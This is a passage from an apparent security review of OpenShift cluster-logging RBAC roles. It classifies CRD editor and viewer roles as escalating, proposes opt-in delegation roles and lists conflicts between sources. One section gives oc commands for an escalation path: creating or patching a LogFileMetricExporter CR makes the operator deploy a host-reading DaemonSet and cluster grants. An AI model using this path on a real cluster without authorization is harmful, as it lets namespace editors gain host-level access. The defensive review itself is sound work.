but that does not change its namespaced CRD scope or protect namespace editors in
openshift-logging.

### Escalation path and commands

Precondition: the matching CLO is installed and no exporter singleton exists.
After explicit delegation, the user creates the otherwise empty CR:

```sh
oc -n openshift-logging create -f - <<'YAML'
apiVersion: logging.openshift.io/v1alpha1
kind: LogFileMetricExporter
metadata:
  name: instance
spec: {}
YAML
# For an existing singleton, change placement instead:
oc -n openshift-logging patch logfilemetricexporters.logging.openshift.io instance --type=merge \
  -p '{"spec":{"nodeSelector":{"kubernetes.io/os":"linux"}}}'
# Test administrator: observe the host-mounted workload and cluster SCC.
oc -n openshift-logging get daemonset logfilesmetricexporter -o yaml
oc get scc logging-scc -o yaml
```

CLO creates the host-reader DaemonSet and cluster grants without requiring the CR
author to have those privileges. Creation and patch are alternatives depending
on whether the singleton already exists.

### Recommended opt-in role

Save as `approved-logfilemetricexporter-editor.yaml`:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: logging-approved-logfilemetricexporter-editor
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: ["logging.openshift.io"]
  resources: ["logfilemetricexporters"]
  verbs: ["get", "list", "watch", "create", "update", "patch", "delete"]
```

Cluster-admin:

```sh
oc create -f approved-logfilemetricexporter-editor.yaml
oc -n openshift-logging create rolebinding approved-logfilemetricexporter-editor \
  --clusterrole=logging-approved-logfilemetricexporter-editor --user=logging-delegate
```

<a id="logfilemetricexporters-view"></a>
### logfilemetricexporters.logging.openshift.io-v1alpha1-view — Escalating

The [controller ClusterRole](https://github.com/openshift/cluster-logging-operator/blob/1a1a8b37e37b6d5bc69f79a4698fcac06ddde4e2/config/rbac/role.yaml) contains get/list/watch
on the resource without aggregation labels. Under rule 4 this is Escalating even
though reading spec/status cannot create the exporter or fetch its host files.
This is conflict C1. Example:
`oc -n openshift-logging get logfilemetricexporters.logging.openshift.io instance -o yaml`,
after [explicit reader delegation](#read-only-delegation).

<a id="read-only-delegation"></a>
## Read-only delegation

For a user needing only reads, the cluster-admin can use this template, replacing
the role name, API group and plural resource with the corresponding values below.
Save one instantiated copy as `approved-logging-reader.yaml`:

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: logging-approved-clusterlogging-reader
  annotations:
    security.openshift.io/namespace-escalation: "Escalating"
rules:
- apiGroups: ["logging.openshift.io"]
  resources: ["clusterloggings"]
  verbs: ["get", "list", "watch"]
```

| Role name | API group | Resource |
| --- | --- | --- |
| logging-approved-clusterlogging-reader | logging.openshift.io | clusterloggings |
| logging-approved-legacy-forwarder-reader | logging.openshift.io | clusterlogforwarders |
| logging-approved-observability-forwarder-reader | observability.openshift.io | clusterlogforwarders |
| logging-approved-logfilemetricexporter-reader | logging.openshift.io | logfilemetricexporters |

For the displayed instance (substitute the corresponding name for another row):

```sh
oc create -f approved-logging-reader.yaml
oc -n openshift-logging create rolebinding approved-clusterlogging-reader \
  --clusterrole=logging-approved-clusterlogging-reader --user=logging-delegate
```

These explicit reads are the policy-controlled path. There is no evidence that
read-only CR access exploits the edit paths above; inventing an exploit would
misrepresent the classification.

## Cluster-scoped CRDs left unchanged

**None.** All four input CRDs are namespaced. The SCC, Namespace, ConsolePlugin,
ClusterRoles and ClusterRoleBindings mentioned above are controller side effects,
not cluster-scoped CRDs in the input directory.

## Conflicts

- **C1 — read-only code opinion versus operator manifests (all four view roles).**
  Get/list/watch retrieves the CR; it does not mutate fields or trigger the edit
  paths. A code-only opinion would be Safe for that authority. The matching
  operator manifests have no aggregation labels, so rule 4 and the
  most-restrictive rule require **Escalating** for all four view files.
- **C2 — explicit editor roles versus controller verb sets.**
  Both forwarder APIs have separate end-user editors with all four static edit
  verbs, while the current controller role only reads the CR. For the exporter,
  no end-user editor exists in the inspected manifests and the static edit adds
  create/update/patch/delete relative to the controller's read rule. These are
  different principals, not proof that the controller itself can edit spec.
  No-aggregation and the executable host/SCC/RBAC paths require **Escalating**
  regardless. The legacy wildcard CSV grants do not constitute aggregated grants.
- **C3 — operand manifests versus operator scope.**
  Vector's standalone manifests grant core metadata access rather than these CRD
  permissions; the other operands provide no equivalent aggregated CRD grant.
  There is no operand Safe aggregation endorsement and no valid comparison of
  Vector's core list/watch verbs to a forwarder's mutation verbs. Operator
  unaggregated roles and privileged side effects determine **Escalating**.
- **C4 — authorization/hardening boundaries versus broad delegation.**
  Service-account collect checks, same-namespace secret loading, singleton
  validation, allowPrivilegedContainer=false, and the hardened exporter limit
  particular actions. They do not eliminate permitted hostPath workloads,
  cluster-scoped writes or legacy forwarding authority. Treating these safeguards
  as a blanket Safe opinion conflicts with the demonstrated paths; the
  most-restrictive result is **Escalating**. The 5.9/current API differences are
  preserved explicitly rather than conflated.

## Validation and formatting

The baseline has admin Escalating annotations but no completed escalation summaries
or Safe/aggregation examples. This review preserves the existing annotation
placement and quoting and follows the prompt's required summary layout.

Validation covers YAML parsing, unchanged names/rules, complete 12-file verdict
coverage, absence of aggregation labels, four namespaced CRD manifests, all
recommended-role YAML, shell syntax and schema structure of reproduction payloads,
summary anchors and commit-pinned source paths, and whitespace review.
No build/generation target references static-cluster-roles; the root
verify-manifests target generates OLM/CVO artifacts, not these catalog role files.
No live exploitation or workload rollout was performed.
